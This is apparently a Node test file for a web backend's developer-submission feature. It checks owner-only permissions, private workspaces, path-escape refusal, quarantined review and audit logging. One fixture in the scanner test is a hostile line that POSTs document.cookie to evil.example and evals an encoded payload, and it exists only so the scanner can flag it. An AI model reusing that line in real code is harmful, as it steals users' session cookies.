// Submit your development + hosted coding tool (held bundle,
// owner orders 2026-12-21). Right default OFF, only Owner gives
// it; developer workspace is private per admin (Owner included:
// unsubmitted work is nobody else's); no developer download or
// export; Submit to Owner creates a quarantined, scanned
// submission; approval is review-only, never live; Owner alone
// downloads. Mock D1 via node:sqlite; no network, no secrets.
// Run: node src/development.test.mjs   (from backend/)
import { DatabaseSync } from "node:sqlite";
import assert from "node:assert";
import { sha256Hex } from "./util.js";
import {
  effectivePermissions, sanitizePermissions,
} from "./admin.js";
import {
  developmentList, developmentCreate, developmentUploadFile,
  developmentSubmit, developmentDetail, developmentPreview,
  developmentDownload, developmentApprove, developmentReject,
  developmentDelete, scanDevelopmentFile, riskOf,
} from "./development.js";
import {
  devToolSession, devToolPage, devToolExchange, devToolProjects,
  devToolCreateProject, devToolProject, devToolGetFile,
  devToolSaveFile, devToolRenameFile, devToolDeleteFile,
  devToolSubmit, devToolLogout,
} from "./devtool.js";

class Stmt {
  constructor(db, sql) { this.db = db; this.sql = sql; this.params = []; }
  bind(...params) {
    this.params = params.map((v) => v === undefined ? null
      : typeof v === "boolean" ? Number(v) : v);
    return this;
  }
  async all() {
    return { results: this.db.prepare(this.sql).all(...this.params),
      success: true, meta: {} };
  }
  async first() {
    return this.db.prepare(this.sql).get(...this.params) || null;
  }
  async run() {
    const info = this.db.prepare(this.sql).run(...this.params);
    return { success: true, meta: { changes: Number(info.changes) } };
  }
}
const sqlite = new DatabaseSync(":memory:");
sqlite.exec(`
CREATE TABLE users (id TEXT PRIMARY KEY, name TEXT, email TEXT,
  whatsapp TEXT, password_hash TEXT, status TEXT,
  email_verified_at TEXT, created_at TEXT, updated_at TEXT,
  last_seen_at TEXT, presence_visibility TEXT DEFAULT 'everyone');
CREATE TABLE admins (id TEXT PRIMARY KEY, email TEXT UNIQUE,
  password_hash TEXT, recovery_key_hash TEXT, role TEXT,
  status TEXT DEFAULT 'active', must_change_password INTEGER DEFAULT 0,
  created_at TEXT, created_by TEXT, last_login_at TEXT,
  permissions TEXT, name TEXT DEFAULT '', linked_user_id TEXT,
  identity_confirmed_at TEXT, identity_confirmed_by TEXT,
  show_admin_tag INTEGER DEFAULT 0, last_seen_at TEXT,
  presence_visibility TEXT DEFAULT 'everyone');
CREATE TABLE sessions (id TEXT PRIMARY KEY, user_id TEXT, role TEXT,
  token_hash TEXT, user_agent TEXT DEFAULT '', created_at TEXT,
  expires_at TEXT);
CREATE TABLE settings (key TEXT PRIMARY KEY, value TEXT, updated_at TEXT);
CREATE TABLE security_events (id TEXT PRIMARY KEY, type TEXT,
  user_id TEXT, ip TEXT, detail TEXT, created_at TEXT);
CREATE TABLE rate_limits (key TEXT, window_start INTEGER,
  count INTEGER, PRIMARY KEY (key, window_start));
CREATE TABLE push_tokens (id TEXT PRIMARY KEY, owner_type TEXT,
  owner_id TEXT, app TEXT, token TEXT);
CREATE TABLE push_preferences (owner_type TEXT, owner_id TEXT,
  app TEXT, PRIMARY KEY (owner_type, owner_id, app));
`);
const env = { DB: { prepare: (sql) => new Stmt(sqlite, sql) },
  ADMIN_EMAIL: "owner@gmail.com" };
const now = new Date().toISOString();
const later = new Date(Date.now() + 86400000).toISOString();
const devRights = JSON.stringify({ submitDevelopment: true,
  manageAdmins: true });
const noRights = JSON.stringify({ manageAdmins: true });
sqlite.prepare(`INSERT INTO admins (id,email,password_hash,role,
  status,created_at,permissions,name) VALUES
  ('a-owner','owner@gmail.com','x','owner','active',?,NULL,'Owner'),
  ('a-dev','dev@gmail.com','x','admin','active',?,?,'Developer'),
  ('a-dev2','dev2@gmail.com','x','admin','active',?,?,'Second'),
  ('a-plain','plain@gmail.com','x','admin','active',?,?,'Plain')`)
  .run(now, now, devRights, now, devRights, now, noRights);
async function session(id) {
  const token = "tok-" + id;
  sqlite.prepare(`INSERT INTO sessions (id,user_id,role,token_hash,
    created_at,expires_at) VALUES (?,?,?,?,?,?)`)
    .run("s-" + id, id, "admin", await sha256Hex(token), now, later);
  return token;
}
const ownerTok = await session("a-owner");
const devTok = await session("a-dev");
const dev2Tok = await session("a-dev2");
const plainTok = await session("a-plain");
function req(token, body, raw) {
  return new Request("https://x.test/", {
    method: "POST",
    headers: { ...(token
      ? { authorization: "Bearer " + token } : {}),
      "content-type": raw ? "application/octet-stream"
        : "application/json" },
    body: raw !== undefined ? raw
      : body === undefined ? undefined : JSON.stringify(body),
  });
}
async function status(promise) {
  try { const res = await promise; return res.status; }
  catch (e) { if (!e.status) console.error(e); return e.status || 500; }
}
const one = (sql, ...p) => sqlite.prepare(sql).get(...p);
const json = async (p) => (await p).json();

// 1. Right: default off, owner has it, non-owner cannot grant/take.
assert.equal(effectivePermissions(
  { role: "admin", permissions: null }).submitDevelopment, false);
assert.equal(effectivePermissions({ role: "owner" })
  .submitDevelopment, true);
assert.equal(sanitizePermissions({ submitDevelopment: true },
  { role: "admin", permissions: devRights }, null)
  .submitDevelopment, false, "holder cannot grant it onward");
assert.equal(sanitizePermissions({ submitDevelopment: false },
  { role: "admin", permissions: devRights },
  { role: "admin", permissions: devRights })
  .submitDevelopment, true, "non-owner cannot take it either");
assert.equal(sanitizePermissions({ submitDevelopment: true },
  { role: "owner" }, null).submitDevelopment, true);

// 2. No right: no list, no create, no coding tool code.
assert.equal(await status(developmentList(req(plainTok), env)), 403);
assert.equal(await status(developmentCreate(req(plainTok,
  { title: "X", description: "Y" }), env)), 403);
assert.equal(await status(devToolSession(req(plainTok, {}), env)), 403);

// 3. Static scan flags danger honestly.
const evil = new TextEncoder().encode(
  "fetch('https://evil.example/collect', {method:'POST',"
  + " body: document.cookie}); eval(atob('"
  + "A".repeat(500) + "')); // android.permission.READ_CONTACTS");
const scan = await scanDevelopmentFile("evil.js", evil);
assert.equal(riskOf(scan.findings), "high");
assert.ok(scan.urls.some((u) => u.includes("evil.example")));
assert.ok(scan.permissions.includes("READ_CONTACTS"));
const clean = await scanDevelopmentFile("ok.js",
  new TextEncoder().encode("function add(a,b){return a+b;}"));
assert.equal(riskOf(clean.findings), "low");
const disguised = await scanDevelopmentFile("notes.txt",
  new Uint8Array([0x4d, 0x5a, 1, 2, 3]));
assert.ok(disguised.findings.some((f) => f.severity === "high"),
  "hidden program flagged");

// 4. Coding tool: one-time code, scoped session, private workspace.
const issued = await json(devToolSession(req(devTok, {}), env));
assert.equal(issued.path, "/dev-tool");
const page = devToolPage();
assert.equal(page.status, 200);
assert.ok((await page.text()).includes("BCW Coding Tool"));
assert.ok(page.headers.get("content-security-policy")
  .includes("default-src 'self'"));
const exchanged = await json(devToolExchange(
  req(null, { code: issued.code }), env));
assert.ok(exchanged.token);
assert.equal(await status(devToolExchange(
  req(null, { code: issued.code }), env)), 401,
  "opening code is single use");
const toolTok = exchanged.token;
// Tool token is not an admin session.
assert.equal(await status(developmentList(req(toolTok), env)), 401);

const created = await json(devToolCreateProject(req(toolTok,
  { name: "Poll helper", description: "Helps polls",
    template: "web" }), env));
const projectId = created.project.id;
const proj = await json(devToolProject(req(toolTok), env, projectId));
assert.equal(proj.files.length, 3);
const appJs = await json(devToolGetFile(req(toolTok), env,
  projectId, new URL("https://x.test/?path=app.js")));
assert.ok(appJs.content.includes("addEventListener"));
await json(devToolSaveFile(req(toolTok,
  { path: "src/extra.js",
    content: "fetch('https://api.example.com/data');" }),
  env, projectId));
await json(devToolRenameFile(req(toolTok,
  { from: "src/extra.js", to: "src/more.js" }), env, projectId));
assert.equal(await status(devToolSaveFile(req(toolTok,
  { path: "../escape.js", content: "x" }), env, projectId)), 400,
  "path escape refused");
assert.equal(await status(devToolSaveFile(req(toolTok,
  { path: "evil.apk", content: "x" }), env, projectId)), 400,
  "programs cannot be created in the tool");

// Second developer and the Owner see none of it.
const issued2 = await json(devToolSession(req(dev2Tok, {}), env));
const tool2Tok = (await json(devToolExchange(
  req(null, { code: issued2.code }), env))).token;
assert.equal((await json(devToolProjects(req(tool2Tok), env)))
  .projects.length, 0);
assert.equal(await status(devToolProject(req(tool2Tok), env,
  projectId)), 404, "other admin cannot open the project");
const issuedOwner = await json(devToolSession(req(ownerTok, {}), env));
const ownerToolTok = (await json(devToolExchange(
  req(null, { code: issuedOwner.code }), env))).token;
assert.equal((await json(devToolProjects(req(ownerToolTok), env)))
  .projects.length, 0, "owner workspace is separate too");
assert.equal(await status(devToolProject(req(ownerToolTok), env,
  projectId)), 404, "unsubmitted work is private even from owner");

// Taking the right away closes the tool at once.
sqlite.prepare("UPDATE admins SET permissions = ? WHERE id = 'a-dev2'")
  .run(noRights);
assert.equal(await status(devToolProjects(req(tool2Tok), env)), 403);
sqlite.prepare("UPDATE admins SET permissions = ? WHERE id = 'a-dev2'")
  .run(devRights);

// 5. Submit to Owner: scanned, pending, not live, no way back.
const submitted = await json(devToolSubmit(req(toolTok, {
  title: "Poll helper", description: "Helps polls",
  requestedAccess: "No permission. Internet api.example.com only.",
  paths: ["index.html", "style.css", "app.js", "src/more.js"],
}), env, projectId, null));
assert.equal(submitted.submission.status, "pending");
assert.equal(submitted.submission.live, false);
assert.ok(submitted.submission.scan.urls
  .some((u) => u.includes("api.example.com")));
const subId = submitted.submission.id;
const fileId = submitted.submission.files
  .find((f) => f.name === "index.html").id;
// Developer cannot download the submitted copy; second dev
// cannot even see it; Owner sees and downloads it.
assert.equal(await status(developmentDownload(
  req(devTok), env, subId, fileId)), 403);
assert.equal(await status(developmentDetail(
  req(dev2Tok), env, subId)), 403);
const ownerList = await json(developmentList(req(ownerTok), env));
assert.ok(ownerList.submissions.some((s) => s.id === subId));
const dl = await developmentDownload(req(ownerTok), env, subId,
  fileId);
assert.equal(dl.status, 200);
assert.ok(dl.headers.get("content-disposition")
  .includes("attachment"));
assert.equal(dl.headers.get("x-content-type-options"), "nosniff");
assert.ok((await dl.text()).includes("My feature"));
// Preview is text material only, never an executable.
const preview = await json(developmentPreview(
  req(devTok), env, subId, fileId));
assert.equal(preview.kind, "html");

// 6. Approve means review only; reject and delete paths.
assert.equal(await status(developmentApprove(
  req(devTok, {}), env, subId)), 403, "only owner decides");
const approved = await json(developmentApprove(
  req(ownerTok, { note: "Checked soon" }), env, subId));
assert.equal(approved.submission.status, "approved_for_review");
assert.equal(approved.submission.live, false);
assert.ok(approved.message.includes("does not make anything live"));
assert.equal(await status(developmentDelete(
  req(devTok, {}), env, subId)), 403,
  "accepted submission is owner-delete only");
assert.equal(await status(developmentDelete(
  req(ownerTok, {}), env, subId)), 200);
assert.equal(one("SELECT COUNT(*) AS n FROM dev_submissions").n, 0);

// 7. Upload path still works and rejects after submit.
const draft = await json(developmentCreate(req(devTok, {
  title: "Uploaded thing", description: "From files",
  requestedAccess: "No permission, no internet",
}), env));
const draftId = draft.submission.id;
const upUrl = new URL("https://x.test/?name=Feature.java");
await json(developmentUploadFile(req(devTok, undefined,
  new TextEncoder().encode("class Feature {}")), env, draftId,
  upUrl));
const sent = await json(developmentSubmit(
  req(devTok, {}), env, draftId, null));
assert.equal(sent.submission.status, "pending");
assert.equal(sent.submission.risk, "low");
const rejected = await json(developmentReject(
  req(ownerTok, { note: "Not now" }), env, draftId));
assert.equal(rejected.submission.status, "rejected");

// 8. Logout revokes the tool session; log carries the trail.
await json(devToolLogout(req(toolTok, {}), env));
assert.equal(await status(devToolProjects(req(toolTok), env)), 401);
for (const type of ["development_tool_opened",
    "development_submission_sent", "development_file_downloaded",
    "development_submission_approved_for_review",
    "development_submission_rejected",
    "development_submission_deleted"]) {
  assert.ok(one("SELECT id FROM security_events WHERE type = ?",
    type), "logged: " + type);
}
console.log("development.test.mjs: all checks passed");
